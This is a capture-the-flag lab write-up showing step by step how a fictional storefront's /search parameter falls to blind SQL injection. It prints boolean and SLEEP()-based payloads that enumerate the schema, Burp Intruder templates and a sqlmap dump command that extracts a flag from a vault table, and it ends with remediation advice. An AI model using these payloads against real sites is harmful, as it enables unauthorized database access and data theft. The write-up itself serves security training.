# Luggage Lift Challenge

## Lab Description
LuggageLift is an online storefront for unclaimed baggage that shares its underlying back-office system with internal office records, including one sealed reference that staff were instructed to keep off the public floor. The objective of the assessment was to prove that the restricted record is reachable from the public storefront and extract it.

## Summary
The **Browse the lots** search functionality (`/search`, parameter `q`) on the LuggageLift storefront is vulnerable to unauthenticated boolean-based and time-based blind SQL injection. Because user-supplied search queries in the `q` parameter are concatenated directly into a backend **MySQL** query without parameterization, an unauthenticated visitor can alter the query logic and infer database contents from application responses and timing delays. This enabled complete enumeration of the `luggagelift` database schema and extraction of the restricted secret stored in the `vault` table.

## Background
Blind SQL injection occurs when an application embeds untrusted user input directly into a database query string without separating code from data, while suppressing direct query output or database error messages in the HTTP response. Even though raw database rows and SQL errors are not displayed on the page, an attacker can still infer information by injecting boolean conditions that alter the number of returned results or conditional time delays (`SLEEP()`). In this application, the `q` search parameter in `/search` is interpolated directly into a `SELECT` query, allowing an attacker to confirm query manipulation via product card counts and extract sensitive records character-by-character using time-based delays.

## Technical Details & Evidence

I started by exploring the **Browse the lots** search functionality (`/search`) with a benign special character (`@`) to establish a baseline response:

```sql
@
```

![Baseline search returning zero lots](../images/ll1.png)

The application returned `0 lots found for "@"` with no errors, establishing a clean baseline for testing query manipulation.

Next, I tested a boolean true condition using a single quote and `OR 1=1` to determine whether the input broke out of the string literal in the SQL query:

```sql
@' OR 1=1 -- -
```

![Boolean true SQL injection test returning all 30 lots](../images/ll2.png)

Instead of returning zero results, the storefront returned `30 lots`, confirming that the single quote terminated the search string and that the injected `OR 1=1` condition evaluated to true.

To confirm boolean-based control over the query logic, I tested a complementary false condition using `OR 1=2`:

```sql
@' OR 1=2 -- -
```

![Boolean false SQL injection test returning zero lots](../images/ll3.png)

The response reverted to `0 lots found`, verifying boolean-based blind SQL injection in the `q` parameter.

Because direct data reflection was not available in the search results, I tested whether time-based blind SQL injection was possible using **MySQL**'s `SLEEP()` function:

```sql
A' AND IF(1=1,SLEEP(5),0)-- -
```

![Time-based SQL injection test using SLEEP(5)](../images/ll4.png)

The HTTP response was delayed by approximately 5 seconds (totaling ~10 seconds across query evaluation), confirming that conditional time delays could be used to exfiltrate data.

I then began enumerating the first table name in the active database by testing whether its length was fewer than 10 characters:

```sql
A' AND IF((SELECT LENGTH(table_name) FROM information_schema.tables WHERE table_schema=DATABASE() LIMIT 1)<10,SLEEP(5),0)-- -
```

![Testing if the first table name length is less than 10](../images/ll5.png)

The response triggered the expected ~5-second delay, confirming the table name was shorter than 10 characters.

I narrowed down the exact length of the first table name by testing for a length of 5 characters:

```sql
A' AND IF((SELECT LENGTH(table_name) FROM information_schema.tables WHERE table_schema=DATABASE() LIMIT 1)=5,SLEEP(5),0)-- -
```

![Confirming the first table name length is 5 characters](../images/ll6.png)

The request again incurred the ~5-second delay, confirming the first table name was exactly 5 characters long.

To extract the first character of the 5-character table name, I used **Burp Suite Intruder** to iterate through lowercase letters (`a`–`z`):

```sql
A' AND IF((SELECT SUBSTRING(table_name,1,1) FROM information_schema.tables WHERE table_schema=DATABASE() LIMIT 1) LIKE 'a',SLEEP(5),0)-- -
```

![Burp Suite Intruder configuration for character enumeration](../images/ll7.png)

![Intruder results for the first character identifying v](../images/ll8.png)

In the Intruder results, payload `v` produced a response time of `10199` ms compared to ~200–280 ms for all other characters, identifying `v` as the first letter.

I repeated the Intruder attack for the second character position:

```sql
A' AND IF((SELECT SUBSTRING(table_name,2,1) FROM information_schema.tables WHERE table_schema=DATABASE() LIMIT 1) LIKE 'a',SLEEP(5),0)-- -
```

![Intruder results for the second character identifying a](../images/ll9.png)

Payload `a` triggered a response delay of `10236` ms, identifying `a` as the second character.

Next, I tested the third character position of the table name:

```sql
A' AND IF((SELECT SUBSTRING(table_name,3,1) FROM information_schema.tables WHERE table_schema=DATABASE() LIMIT 1) LIKE 'a',SLEEP(5),0)-- -
```

![Intruder results for the third character identifying u](../images/ll10.png)

Payload `u` triggered a response delay of `10220` ms, identifying `u` as the third character.

I continued with the fourth character position:

```sql
A' AND IF((SELECT SUBSTRING(table_name,4,1) FROM information_schema.tables WHERE table_schema=DATABASE() LIMIT 1) LIKE 'a',SLEEP(5),0)-- -
```

![Intruder results for the fourth character identifying l](../images/ll11.png)

Payload `l` triggered a response delay of `10229` ms, identifying `l` as the fourth character.

I then enumerated the fifth and final character position of the table name:

```sql
A' AND IF((SELECT SUBSTRING(table_name,5,1) FROM information_schema.tables WHERE table_schema=DATABASE() LIMIT 1) LIKE 'a',SLEEP(5),0)-- -
```

![Intruder results for the fifth character identifying t](../images/ll12.png)

Payload `t` triggered a response delay of `10218` ms, completing the table name as `vault`.

With the `vault` table identified, I next determined the total number of columns in `vault` using **Burp Suite Intruder** numeric payloads (`1`–`10`):

```sql
A' AND IF((SELECT COUNT(*) FROM information_schema.columns WHERE table_schema=DATABASE() AND table_name='vault')=§3§,SLEEP(5),0)-- -
```

![Intruder results confirming the vault table has 2 columns](../images/ll13.png)

Payload `2` triggered a response delay of `10219` ms, confirming that the `vault` table contains 2 columns.

Next, I determined the character length of the first column name in `vault` using numeric payloads (`1`–`20`):

```sql
A' AND IF((SELECT LENGTH(column_name) FROM information_schema.columns WHERE table_schema=DATABASE() AND table_name='vault' LIMIT 1)=§1§,SLEEP(5),0)-- -
```

![Intruder results confirming the first column name length is 2 characters](../images/ll14.png)

Payload `2` produced a response time of `10239` ms, confirming that the first column name is 2 characters long.

I then enumerated the first and second characters of the first column name in `vault`:

```sql
A' AND IF((SELECT SUBSTRING(column_name,1,1) FROM information_schema.columns WHERE table_schema=DATABASE() AND table_name='vault' LIMIT 1) LIKE '§a§',SLEEP(5),0)-- -
```

![Intruder results for the first character of column 1 identifying i](../images/ll15.png)

```sql
A' AND IF((SELECT SUBSTRING(column_name,2,1) FROM information_schema.columns WHERE table_schema=DATABASE() AND table_name='vault' LIMIT 1) LIKE '§a§',SLEEP(5),0)-- -
```

![Intruder results for the second character of column 1 identifying d](../images/ll16.png)

Payloads `i` (`10210` ms) and `d` (`10213` ms) triggered the expected time delays, revealing the first column name to be `id`.

Next, I used a **Burp Suite Intruder** cluster-bomb/multi-position attack (`LIMIT 1,1`) to enumerate all characters of the second column name in `vault` simultaneously:

```sql
A' AND IF((SELECT SUBSTRING(column_name,§1§,1) FROM information_schema.columns WHERE table_schema=DATABASE() AND table_name='vault' LIMIT 1,1) LIKE '§a§',SLEEP(5),0)-- -
```

![Intruder results spelling out the second column name secret](../images/ll17.png)

The delayed responses (`10212`–`10214` ms) mapped each character position in order: position `1` = `s`, position `2` = `e`, position `3` = `c`, position `4` = `r`, position `5` = `e`, and position `6` = `t`, revealing the second column name to be `secret`.

With both columns (`id` and `secret`) identified, I determined the length of the value stored in the `secret` column using **Burp Suite Intruder** numeric payloads from `1` to `50`:

```sql
A' AND IF((SELECT LENGTH(secret) FROM vault LIMIT 1)=§5§,SLEEP(5),0)-- -
```

![Burp Suite Intruder configuration for secret length enumeration](../images/ll18.png)

![Intruder results confirming the secret length is 42 characters](../images/ll19.png)

Payload `42` returned a response time of `10199` ms, confirming the stored secret was 42 characters long.

Finally, to automate extracting the full 42-character string cleanly, I passed the captured HTTP request (`req.txt`) to **sqlmap** targeting the `vault` table and the `id` and `secret` columns:

```bash
sqlmap -r req.txt --dbms=MySQL --technique=T --time-sec=5 -T vault -C id,secret --dump --batch
```

![sqlmap dumping the flag from the vault table](../images/ll20.png)

**sqlmap** confirmed the database name `luggagelift` and dumped the single entry from the `vault` table (`id`: `1`), retrieving the 42-character flag in the `WEBVERSE{...}` format (redacted in the screenshot).

This confirmed that the **Browse the lots** search parameter (`q`) is vulnerable to unauthenticated boolean-based and time-based blind SQL injection, allowing an external attacker to enumerate the back-office database schema and extract restricted records from the `vault` table.

## Impact

### Proven in this lab
- **Bypass of public catalog search restrictions:** Manipulated the `q` parameter in `/search` using boolean payloads (`OR 1=1`) to return all `30` catalog lots regardless of search criteria.
- **Unauthenticated database schema enumeration:** Enumerated the active database name (`luggagelift`), identified the restricted `vault` table, and mapped its column structure (`id`, `secret`) using time-based blind SQL injection.
- **Extraction of restricted back-office records:** Retrieved the 42-character sealed reference (`WEBVERSE{...}` flag) from row `1` of the `vault` table, demonstrating full read access to internal records meant to be isolated from the public storefront.

## Remediation Advice

1. **Use parameterized queries (prepared statements) for all database queries:** Update the search handler behind `/search` (and across the application) so that the `q` search parameter (and `category` parameter) is bound as a typed query parameter rather than concatenated directly into the SQL statement. Prepared statements ensure the database treats user-supplied search terms strictly as literal data, preventing injected SQL operators or functions like `SLEEP()` from executing.
2. **Apply supplementary defence-in-depth controls:** The following controls provide additional layers of protection, though they are supplementary and must not be implemented in isolation as a substitute for parameterized queries:
   - **Enforce least privilege on the database account:** Configure the database user utilized by the public storefront so it only has `SELECT` permissions on public catalog tables, revoking access to sensitive internal tables such as `vault` and restricting access to `information_schema` where feasible.
   - **Implement strict input validation:** Validate the `q` and `category` parameters on the server side against expected character sets and reasonable length limits before passing them to database queries.
   - **Deploy rate limiting and anomaly monitoring:** Configure rate limiting and alerting on repeated requests or abnormal query response times on `/search` to detect and throttle automated character-by-character enumeration tools such as **Burp Suite Intruder** and **sqlmap**.